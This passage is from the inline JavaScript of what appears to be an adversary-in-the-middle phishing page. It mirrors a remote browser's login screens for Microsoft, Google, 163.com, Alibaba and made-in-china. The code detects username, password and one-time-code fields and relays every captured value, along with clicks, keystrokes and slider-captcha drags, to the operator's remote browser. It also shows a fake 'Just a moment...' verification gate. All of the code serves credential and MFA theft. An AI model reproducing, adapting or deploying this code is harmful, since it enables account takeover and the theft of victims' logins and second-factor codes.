      }
    }
    if (!iconHref && u.origin && u.origin !== "null") { iconHref = u.origin + "/favicon.ico"; }
    var favEl = document.getElementById("__fav");
    if (favEl && iconHref) { favEl.setAttribute("href", iconHref); }

    syncAttr(doc.documentElement, document.documentElement, ["lang", "class", "style"]);
    document.documentElement.style.colorScheme = "light";

    var b = document.getElementById("__b");
    if (!b) {
      b = document.createElement("base");
      b.id = "__b";
      document.head.insertBefore(b, document.head.firstChild);
    }
    b.href = base;

    var css = doc.querySelectorAll('link[rel="stylesheet"], style');
    var cssKey = "", cssH = 2166136261;
    for (var ck = 0; ck < css.length; ck++) {
      var cn = css[ck];
      var cs = cn.tagName === "LINK" ? (cn.getAttribute("href") || "") : (cn.textContent || "");
      cssKey += cs.length + ":" + (cn.tagName === "LINK" ? cs : "");
      for (var ci2 = 0; ci2 < cs.length; ci2 += 17) {
        cssH ^= cs.charCodeAt(ci2);
        cssH = (cssH * 16777619) >>> 0;
      }
    }
    cssKey += "|" + cssH;
    if (cssKey !== shownCSS) {
      shownCSS = cssKey;
      var old = document.querySelectorAll("[data-bm-css]");
      for (var i = 0; i < old.length; i++) { old[i].parentNode.removeChild(old[i]); }
      for (var j = 0; j < css.length; j++) {
        var c = document.importNode(css[j], true);
        c.setAttribute("data-bm-css", "1");
        document.head.appendChild(c);
      }
      var force = document.createElement("style");
      force.setAttribute("data-bm-css", "1");
      force.textContent = "html{visibility:visible!important;opacity:1!important}body{visibility:visible!important;opacity:1!important}.zero-opacity{opacity:1!important}";
      document.head.appendChild(force);
    }

    syncAttr(doc.body, document.body, ["class", "style"]);
    // Microsoft's SAS pages ship with body style="display:none" until
    // their bootstrap script runs. A snapshot can catch that pre-script state
    // (and its innerText/signature then looks unchanged after the script runs),
    // which left the mirror permanently blank. Never hide the mirrored root.
    try {
      if (document.documentElement && getComputedStyle(document.documentElement).display === "none") {
        document.documentElement.style.setProperty("display", "block", "important");
      }
      if (document.body && getComputedStyle(document.body).display === "none") {
        document.body.style.setProperty("display", "block", "important");
      }
    } catch (e) {}

    var kids = document.body.childNodes;
    for (var k = kids.length - 1; k >= 0; k--) {
      var n = kids[k];
      if (!n.hasAttribute || !n.hasAttribute("data-bm")) {
        if (n.id !== "__b") { document.body.removeChild(n); }
      }
    }

    // map child frame snapshots by iframe index and prepare parsed iframes
    var frameMap = {};
    for (var fm = 0; fm < frames.length; fm++) {
      var fr = frames[fm];
      if (fr && typeof fr.i === "number" && fr.h) { frameMap[fr.i] = fr; }
    }
    var docFrames = doc.querySelectorAll("iframe");
    for (var df = 0; df < docFrames.length; df++) {
      var fel = docFrames[df], fd = frameMap[df];
      if (fd) {
        fel.removeAttribute("src");
        fel.setAttribute("srcdoc", fd.h);
        fel.setAttribute("data-bm-srcdoc", "1");
        fel.setAttribute("data-bm-k", fd.k || "");
        fel.setAttribute("data-bm-u", fd.u || "");
      } else {
        fel.style.pointerEvents = "none";
      }
    }
    var links = doc.querySelectorAll("[target]");
    for (var t = 0; t < links.length; t++) { links[t].removeAttribute("target"); }

    var src = doc.body.childNodes;
    for (var s = 0; s < src.length; s++) {
      document.body.appendChild(document.importNode(src[s], true));
    }
    var newFrames = document.querySelectorAll("iframe");
    for (var nf = 0; nf < newFrames.length; nf++) {
      var nEl = newFrames[nf], fd2 = frameMap[nf], o2 = oldFrames[nf];
      if (fd2) {
        if (o2 && o2.getAttribute("data-bm-srcdoc") === "1" && o2.getAttribute("data-bm-k") === (fd2.k || "")) {
          if (nEl.parentNode) { nEl.parentNode.replaceChild(o2, nEl); }
          o2.__bmKeep = keep;
        } else {
          nEl.__bmKeep = keep;
          mountFrame(nEl);
        }
      } else {
        var nsrc = nEl.getAttribute("src");
        var o3 = nsrc ? keptSrc[nsrc] : null;
        if (o3 && o3.parentNode === null) { nEl.parentNode.replaceChild(o3, nEl); }
      }
    }
    kick();
    if (doc.title) { document.title = doc.title; }

    var mainInfo = { doc: document, win: window, frame: null, idx: -1, prefix: "" };
    wireDoc(mainInfo, keep);

    var pf = passField();
    if (pf) {
      // only a field that really was a password box gets the reveal toggle
      if (!pf.getAttribute("data-bm-type")) { pf.setAttribute("data-bm-type", pf.type); }
      if (pf.getAttribute("data-bm-type") === "password") { pf.type = revealed ? "text" : "password"; }
    }
    var cbs = document.querySelectorAll("input[type=checkbox]");
    if (pf) {
      for (var ci = 0; ci < cbs.length; ci++) { cbs[ci].checked = revealed; }
    }
    if (focusPending) {
      if (maybeFocus(focusPending.key, focusPending.pos)) { focusPending = null; }
    }
  }

  function visible(sel) {
    var docs = docList();
    for (var di = 0; di < docs.length; di++) {
      var info = docs[di], list = info.doc.querySelectorAll(sel);
      for (var i = 0; i < list.length; i++) {
        var b = list[i].getBoundingClientRect();
        if (b.width && b.height && b.right > 0 && b.bottom > 0 && fieldVisible(list[i], info)) { return list[i]; }
      }
    }
    return null;
  }

  // otpField returns a visible one-time-code box (AAD/Microsoft uses type=tel,
  // maxlength=6, autocomplete=one-time-code on its "Enter code" page). It must
  // be handled before userAndPass/passField so the code is relayed as kind=code
  // instead of being mistaken for a username or password.
  function otpField() {
    var fields = visibleList();
    for (var i = 0; i < fields.length; i++) {
      if (isOtpLike(fields[i].el)) { return fields[i]; }
    }
    return null;
  }

  // passField returns the field that holds the secret. It is not simply "the
  // input that is not an email one": made-in-china types its address box as
  // type=text, and covering that with the reveal toggle would turn the address
  // into a password box.
  function passField() {
    var docs = docList(), fallback = null;
    for (var di = 0; di < docs.length; di++) {
      var info = docs[di];
      var l = info.doc.querySelectorAll("input");
      for (var i = 0; i < l.length; i++) {
        var e = l[i], b = e.getBoundingClientRect();
        // AAD keeps the password input in the DOM on the identifier step, collapsed
        // to ~10px, so a non-zero box is not enough to call it the active field.
        // MIC also keeps an off-screen dummy username input at x=-9812.
        if (b.width < 60 || !b.height || b.right <= 0 || b.bottom <= 0) { continue; }
        if (e.type === "hidden" || e.type === "checkbox" || e.type === "radio" || e.type === "submit" || e.type === "button") { continue; }
        if (isOtpLike(e)) { continue; }
        if (e.type === "password") { return e; }
        if (e.type === "text" || e.type === "tel") {
          if (e.type === "text" && (/^(username|email)$/i.test(e.autocomplete || "") || e.name === "loginfmt" || e.id === "identifierId")) { continue; }
          if (e.type === "text" && (e.value || "").indexOf("@") > 0) { continue; }
          if (!fallback) { fallback = e; }
        }
      }
    }
    return fallback;
  }

  // anyField reports whether the page has a visible editable input. It is the
  // real test for "a field-less challenge page" (MIC's address box is
  // autocomplete=username type=text, which passField deliberately skips).
  function anyField() {
    var docs = docList();
    for (var di = 0; di < docs.length; di++) {
      var info = docs[di], l = info.doc.querySelectorAll("input");
      for (var i = 0; i < l.length; i++) {
        var e = l[i], b = e.getBoundingClientRect();
        if (b.width < 20 || !b.height || b.right <= 0 || b.bottom <= 0) { continue; }
        if (/^(hidden|checkbox|radio|submit|button|file|image)$/.test(e.type)) { continue; }
        if (e.disabled) { continue; }
        return e;
      }
    }
    return null;
  }

  function visibleList() {
    var out = [], docs = docList();
    for (var di = 0; di < docs.length; di++) {
      var info = docs[di], l = info.doc.querySelectorAll("input");
      for (var i = 0; i < l.length; i++) {
        var e = l[i];
        if (/^(hidden|checkbox|radio|submit|button|file|image)$/.test(e.type || "")) { continue; }
        if (!fieldVisible(e, info)) { continue; }
        out.push({ el: e, info: info });
      }
    }
    return out;
  }

  function isOtpLike(e) {
    if (/^codeEntry-\d+$/.test(e.id || "") || e.id === "iOttText") { return true; }
    var nm = ((e.name || "") + " " + (e.id || "") + " " + (e.getAttribute("autocomplete") || "")).toLowerCase();
    if (/one-time-code|otp|otc|totp/.test(nm)) { return true; }
    if (e.maxLength === 6 && (e.inputMode === "numeric" || e.type === "tel" || e.type === "number")) { return true; }
    return false;
  }

  function splitOtpFields(info) {
    var doc = info ? info.doc : document;
    return Array.prototype.slice.call(doc.querySelectorAll('input[id^="codeEntry-"]')).filter(function (e) {
      var r = e.getBoundingClientRect();
      return r.width > 10 && r.height > 0 && r.right > 0 && r.bottom > 0;
    }).sort(function (a, b) {
      return parseInt(a.id.slice(10), 10) - parseInt(b.id.slice(10), 10);
    });
  }

  function otpValue(f) {
    if (!/^codeEntry-\d+$/.test(f.el.id || "")) { return fieldValue(f); }
    var els = splitOtpFields(f.info), out = "";
    for (var i = 0; i < els.length; i++) {
      out += els[i].value || typed[fieldKey(els[i], f.info)] || "";
    }
    return out;
  }

  function handleSplitOtpInput(el, info, ev) {
    if (!/^codeEntry-\d+$/.test(el.id || "")) { return false; }
    var els = splitOtpFields(info), idx = els.indexOf(el);
    if (idx < 0) { return false; }
    var v = el.value || "";
    if (v.length > 1) {
      for (var i = 0; i < els.length; i++) {
        var ch = v.charAt(i) || "";
        if (els[i].value !== ch) {
          els[i].value = ch;
          els[i].dispatchEvent(new Event("input", { bubbles: true }));
          els[i].dispatchEvent(new Event("change", { bubbles: true }));
        }
      }
      var last = Math.min(v.length, els.length) - 1;
      if (last >= 0 && els[last]) { els[last].focus(); }
    } else if (v.length === 1 && idx + 1 < els.length) {
      els[idx + 1].focus();
    }
    var complete = els.length > 0;
    for (var j = 0; j < els.length; j++) {
      if (!(els[j].value || "")) { complete = false; break; }
    }
    if (!complete) { info.doc.__bmOtpDone = 0; }
    if (complete && ev && ev.isTrusted && !info.doc.__bmOtpDone) {
      info.doc.__bmOtpDone = 1;
      submitSoon();
    }
    return true;
  }

  function isUserLike(e) {
    if (!e || /^(hidden|checkbox|radio|submit|button|file|image|password)$/.test(e.type || "")) { return false; }
    var ac = (e.getAttribute("autocomplete") || "").toLowerCase();
    var nm = ((e.name || "") + " " + (e.id || "")).toLowerCase();
    if (/pwd|pass/.test(nm) && !/email|account|username|user|login|identifier/.test(nm)) { return false; }
    if (e.type === "email" || ac.indexOf("username") >= 0 || ac.indexOf("email") >= 0 || e.id === "identifierId") { return true; }
    if (/(^|[^a-z])(email|account|username|user|login|loginid|loginfmt|identifier)([^a-z]|$)/.test(nm)) { return true; }
    if ((e.type === "text" || e.type === "tel" || e.type === "number" || e.type === "search") && !isOtpLike(e)) { return true; }
    return false;
  }

  function effectiveIsPassword(e) {
    return e.type === "password" || e.getAttribute("data-bm-type") === "password";
  }

  function fieldValue(f) {
    var v = f.el.value || "";
    if (!v) { v = typed[fieldKey(f.el, f.info)] || ""; }
    return v;
  }

  // userAndPass detects one-step forms that show both the account and password
  // boxes (163.com's URS iframe, Alibaba's password step) and sends both values
  // together so the remote browser can fill and submit them in one go.
  function userAndPass() {
    var fields = visibleList(), pw = null, user = null;
    for (var i = 0; i < fields.length; i++) {
      var f = fields[i], e = f.el;
      if (effectiveIsPassword(e)) { if (!pw) { pw = f; } continue; }
      if (isUserLike(e) && !user) { user = f; }
    }
    if (!pw || !user || pw.el === user.el) { return null; }
    var uv = fieldValue(user);
    if (!uv) {
      for (var k in typed) { if (typed[k] && typed[k].indexOf("@") > 0) { uv = typed[k]; break; } }
    }
    if (!uv && !/^(email|account|username|login|loginid|loginfmt)$/i.test(user.el.name || "")) { return null; }
    return { user: uv, pass: fieldValue(pw) };
  }

  function submitSoon() {
    var otf = otpField();
    if (otf) {
      var ov = otpValue(otf);
      if (!ov) {
        for (var ok in typed) { if (typed[ok] && /^\d{4,8}$/.test(typed[ok])) { ov = typed[ok]; break; } }
      }
      if (ov) {
        send({ t: "submit", kind: "code", pass: ov });
        return;
      }
    }
    var both = userAndPass();
    if (both) {
      send({ t: "submit", kind: "both", user: both.user, pass: both.pass });
      return;
    }
    var pass = passField();
    if (pass) {
      var pv = pass.value || typed[keyOf(pass)] || "";
      for (var k in typed) { if (!pv && /^\d{4,8}$/.test(typed[k])) { pv = typed[k]; } }
      // a box that is not a password (MIC types its address as text) is the user step
      var isPw = pass.getAttribute("data-bm-type") === "password" || pass.type === "password";
      var ip = isPw && (pass.type === "tel" || pass.autocomplete === "one-time-code" ||
        /^(otc|code|totp)$/i.test(pass.name || "") ||
        (pass.maxLength === 6 && /^\d{4,8}$/.test(pv)));
      send({ t: "submit", kind: ip ? "code" : (isPw ? "pass" : "user"), pass: pv, user: isPw ? "" : pv });
      return;
    }
    var user = visible("#identifierId, input[type=email]");
    if (!user) { user = visible('input[autocomplete="username"], input[name="loginfmt"], input[name="username"], input[name="account"], input[name="email"]'); }
    if (!user) { user = visible("input[type=text], input[type=tel]"); }
    var u = user ? (user.value || typed[keyOf(user)] || "") : "";
    if (!u) { u = typed["identifierId"] || ""; }
    if (!u) {
      for (var k2 in typed) { if (typed[k2] && typed[k2].indexOf("@") > 0) { u = typed[k2]; break; } }
    }
    send({ t: "submit", kind: "user", user: u });
  }

  function isNext(el) {
    var b = el.closest ? el.closest("button, [role=button], input[type=submit]") : null;
    if (!b) { b = el; }
    if (b.id && (/Next$/i.test(b.id) || /^(dologin|login|signin|submit|loginbtn|submitbtn)$/i.test(b.id))) { return true; }
    var lab = (b.innerText || b.value || "").replace(/\s+/g, " ").trim();
    if (/^(next|sign in|signin|continue|verify|yes|not now)$/i.test(lab)) { return true; }
    var compact = lab.replace(/\s+/g, "");
    if (/^(登录|下一步|继续)$/.test(compact)) { return true; }
    return false;
  }

  function hitAct(info, x, y) {
    var l = info.doc.querySelectorAll("a,button,[role=button],input[type=submit],input[type=button]"), best = null, ba = 0;
    for (var i = 0; i < l.length; i++) {
      var r = l[i].getBoundingClientRect();
      if (!r.width) { continue; }
      if (x < r.left || x > r.right || y < r.top || y > r.bottom) { continue; }
      var a = r.width * r.height;
      if (!best || a < ba) { best = l[i]; ba = a; }
    }
    return best;
  }

  function absX(info, x) {
    if (!info.frame) { return x; }
    var r = info.frame.getBoundingClientRect();
    return x + r.left + (info.frame.clientLeft || 0);
  }

  function absY(info, y) {
    if (!info.frame) { return y; }
    var r = info.frame.getBoundingClientRect();
    return y + r.top + (info.frame.clientTop || 0);
  }

  function overIframe(info, x, y) {
    var l = info.doc.querySelectorAll("iframe");
    for (var i = 0; i < l.length; i++) {
      var r = l[i].getBoundingClientRect();
      if (r.width && r.height && x >= r.left && x <= r.right && y >= r.top && y <= r.bottom) { return true; }
    }
    return false;
  }

  function handleClick(e, info) {
    if (castOn) { e.preventDefault(); return; }
    if (suppressClick && Date.now() < suppressClick) { e.preventDefault(); return; }
    var lx = e.clientX, ly = e.clientY;
    if (!lx && !ly) {
      // keyboard activation and some automation send no coordinates
      var t0 = e.target.closest ? (e.target.closest("a, button, [role=button]") || e.target) : e.target;
      if (t0 && t0.getBoundingClientRect) {
        var r0 = t0.getBoundingClientRect();
        lx = r0.left + r0.width / 2;
        ly = r0.top + r0.height / 2;
      }
    }
    var rv = e.target.closest ? e.target.closest("input[type=checkbox], [role=checkbox], label, [jsname=V67aGc]") : null;
    if (rv && toggleReveal(rv)) { e.preventDefault(); return; }
    var act = (e.target.closest ? e.target.closest("a, button, [role=button]") : null) || hitAct(info, lx, ly);
    // The rebuilt page can nest controls in large clickable wrappers (a whole
    // card, a hero link). If the point sits on something smaller, use that.
    var under = hitAct(info, lx, ly);
    if (under && act && under !== act) {
      var ra = act.getBoundingClientRect(), ru = under.getBoundingClientRect();
      if (ru.width * ru.height < ra.width * ra.height) { act = under; }
    }
    var ax = absX(info, lx), ay = absY(info, ly);
    if (act && isNext(act)) {
      e.preventDefault();
      // challenge pages carry no field; there Next is just a click
      if (!anyField()) {
        send({ t: "el", i: act.id || "", j: act.getAttribute("jsname") || "", tx: (act.innerText || "").trim().slice(0, 40), x: ax, y: ay });
        return;
      }
      submitSoon();
      return;
    }
    if (act) {
      e.preventDefault();
      send({ t: "el", i: act.id || "", j: act.getAttribute("jsname") || "", tx: (act.innerText || "").trim().slice(0, 40), x: ax, y: ay });
      return;
    }
    send({ t: "click", x: ax, y: ay });
    var fr = info.doc.querySelectorAll("iframe");
    for (var i = 0; i < fr.length; i++) {
      if (fr[i].getAttribute("data-bm-srcdoc") === "1") { continue; }
      var r = fr[i].getBoundingClientRect();
      if (lx >= r.left && lx <= r.right && ly >= r.top && ly <= r.bottom) {
        send({ t: "tap" });
        break;
      }
    }
  }

  function handleSubmit(e, info) {
    e.preventDefault();
    // A form submit is only a login step when the primary control did it. The
    // vendor's other submit buttons ("Continue with Google", "Sign in with QR
    // Code") must be relayed as clicks, or the step never leaves the page.
    var sub = e.submitter;
    if (sub && !isNext(sub)) {
      var r = sub.getBoundingClientRect();
      send({ t: "el", i: sub.id || "", j: sub.getAttribute("jsname") || "",
        tx: (sub.innerText || sub.value || "").trim().slice(0, 40),
        x: absX(info, r.left + r.width / 2), y: absY(info, r.top + r.height / 2) });
      return;
    }
    submitSoon();
  }

  function handleKeydown(e, info) {
    if (castOn) {
      // printable keys go through the hidden input's input event, which also
      // carries mobile virtual-keyboard text; control keys are sent directly
      if (e.key && e.key.length === 1 && !e.ctrlKey && !e.metaKey && !e.altKey) { return; }
      e.preventDefault();
      send({ t: "k", a: "down", k: e.key, c: e.code, vk: e.keyCode, mod: mods(e) });
      return;
    }
    if (e.key === "Enter") {
      var t = e.target;
      if (t && (t.tagName === "INPUT" || t.tagName === "TEXTAREA" || t.tagName === "BUTTON")) {
        e.preventDefault();
        submitSoon();
      }
    }
  }

  function mods(e) {
    return (e.altKey ? 1 : 0) | (e.ctrlKey ? 2 : 0) | (e.metaKey ? 4 : 0) | (e.shiftKey ? 8 : 0);
  }

  function ensureDocHandlers(info) {
    var doc = info.doc;
    if (doc.__bmHandlers) { return; }
    doc.__bmHandlers = 1;
    doc.addEventListener("click", function (e) { handleClick(e, info); }, true);
    doc.addEventListener("submit", function (e) { handleSubmit(e, info); }, true);
    doc.addEventListener("keydown", function (e) { handleKeydown(e, info); }, true);

    var pDown = null, pDragging = false;
    function wantsDrag(t, x, y) {
      if (t && t.closest && t.closest("#nc_1_n1z, .yidun_slider, #yidun_slider, .nc_1_n1z")) { return true; }
      if (info.frame && info.frame.id === "baxia-dialog-content") { return true; }
      if (!info.frame && overIframe(info, x, y)) { return true; }
      return false;
    }
    doc.addEventListener("pointerdown", function (e) {
      if (castOn) { return; }
      var t = e.target;
      if (t && t.closest && t.closest("input, textarea, select, button, a, [role=button], label")) { return; }
      if (!wantsDrag(t, e.clientX, e.clientY)) { return; }
      pDown = { x: e.clientX, y: e.clientY };
      pDragging = false;
    }, true);
    doc.addEventListener("pointermove", function (e) {
      if (!pDown || castOn) { return; }
      var dx = e.clientX - pDown.x, dy = e.clientY - pDown.y;
      if (!pDragging && Math.sqrt(dx * dx + dy * dy) > 5) {
        pDragging = true;
        send({ t: "md", x: absX(info, pDown.x), y: absY(info, pDown.y) });
      }
      if (pDragging) { send({ t: "mm", x: absX(info, e.clientX), y: absY(info, e.clientY) }); }
    }, true);
    function endDrag(e, cancelled) {
      if (!pDown) { return; }
      if (pDragging) {
        send({ t: "mu", x: absX(info, e.clientX), y: absY(info, e.clientY) });
        pDragging = false;
        suppressClick = Date.now() + 350;
      }
      pDown = null;
    }
    doc.addEventListener("pointerup", function (e) { endDrag(e, false); }, true);
    doc.addEventListener("pointercancel", function (e) { endDrag(e, true); }, true);
  }

  callTopHandlers();

  document.addEventListener("keyup", function (e) {
    if (!castOn) { return; }
    e.preventDefault();
    send({ t: "k", a: "up", k: e.key, c: e.code, vk: e.keyCode, mod: mods(e) });
  }, true);

  document.addEventListener("paste", function (e) {
    if (!castOn) { return; }
    var cd = e.clipboardData || window.clipboardData;
    var text = cd ? cd.getData("text") : "";
    if (text) { e.preventDefault(); send({ t: "p", text: text }); }
  }, true);

  document.addEventListener("wheel", function (e) {
    if (!castOn) { return; }
    e.preventDefault();
    var dx = e.deltaX || 0, dy = e.deltaY || 0;
    if (e.shiftKey && !dx) { dx = dy; dy = 0; }
    send({ t: "w", x: e.clientX, y: e.clientY, d: dy, dx: dx });
  }, { passive: false, capture: true });

  if (kbd) {
    kbd.addEventListener("input", function () {
      if (!castOn) { kbd.value = ""; return; }
      var v = kbd.value;
      if (v) { send({ t: "p", text: v }); }
      kbd.value = "";
    });
    kbd.addEventListener("beforeinput", function (e) {
      if (!castOn) { return; }
      if (e.inputType && e.inputType.indexOf("delete") === 0) {
        e.preventDefault();
        send({ t: "k", a: "down", k: "Backspace", c: "Backspace", vk: 8, mod: 0 });
      }
    });
  }

  // cast-mode pointer relay: md on press, mm while dragging, mu on release.
  // A slider captcha is exactly press -> moves -> release.
  var castDown = false;
  if (cv) {
    cv.addEventListener("pointerdown", function (e) {
      if (!castOn) { return; }
      e.preventDefault();
      castDown = true;
      try { cv.setPointerCapture(e.pointerId); } catch (err) {}
      if (kbd) { try { kbd.focus({ preventScroll: true }); } catch (err) { try { kbd.focus(); } catch (e2) {} } }
      send({ t: "md", x: e.clientX, y: e.clientY });
    });
    cv.addEventListener("pointermove", function (e) {
      if (!castOn || !castDown) { return; }
      send({ t: "mm", x: e.clientX, y: e.clientY });
    });
    cv.addEventListener("pointerup", function (e) {
      if (!castOn || !castDown) { return; }
      castDown = false;
      send({ t: "mu", x: e.clientX, y: e.clientY });
    });
    cv.addEventListener("pointercancel", function (e) {
      if (!castOn || !castDown) { return; }
      castDown = false;
      send({ t: "mu", x: e.clientX, y: e.clientY });
    });
  }

  var lastY = -1;
  window.addEventListener("scroll", function () {
    var y = Math.round(window.scrollY);
    if (y === lastY) { return; }
    lastY = y;
    send({ t: "scroll", y: y });
  }, { passive: true });

  var st = null;
  window.addEventListener("resize", function () {
    clearTimeout(st);
    st = setTimeout(function () { sendEnv(); }, 150);
  });

  /* ---- fallback screencast ---- */

  function cast(on) {
    if (on === castOn) { return; }
    castOn = on;
    cv.classList.toggle("on", on);
    if (on && !ctx) { ctx = cv.getContext("2d", { alpha: false }); }
  }

  var pending = null, drawing = false;
  function drawFrame(m) {
    pending = m;
    if (drawing) { return; }
    drawing = true;
    var f = pending;
    pending = null;
    var raw = atob(f.d), n = raw.length, u8 = new Uint8Array(n);
    for (var i = 0; i < n; i++) { u8[i] = raw.charCodeAt(i); }
    var blob = new Blob([u8], { type: "image/jpeg" });
    createImageBitmap(blob).then(function (bmp) {
      if (cv.width !== f.w || cv.height !== f.h) { cv.width = f.w; cv.height = f.h; }
      ctx.drawImage(bmp, 0, 0);
      markPage();
      if (firstPage) { clearTimeout(firstPage); firstPage = null; }
      drawing = false;
      if (pending) { drawFrame(pending); }
    }, function () { drawing = false; });
  }

  function callTopHandlers() {
    ensureDocHandlers({ doc: document, win: window, frame: null, idx: -1, prefix: "" });
  }

  if (TS_REQUIRED) {
    document.title = "Just a moment...";
    requireTurnstile();
  } else {
    document.title = "Loading…";
    if (ov) { ov.classList.add("hide"); }
    if (sp) { sp.classList.remove("hide"); }
  }
  // Start the remote browser immediately in parallel with the verification
  // page; the snapshot is revealed as soon as both are ready.
  startConnect();

})();
</script>
</body></html>


`
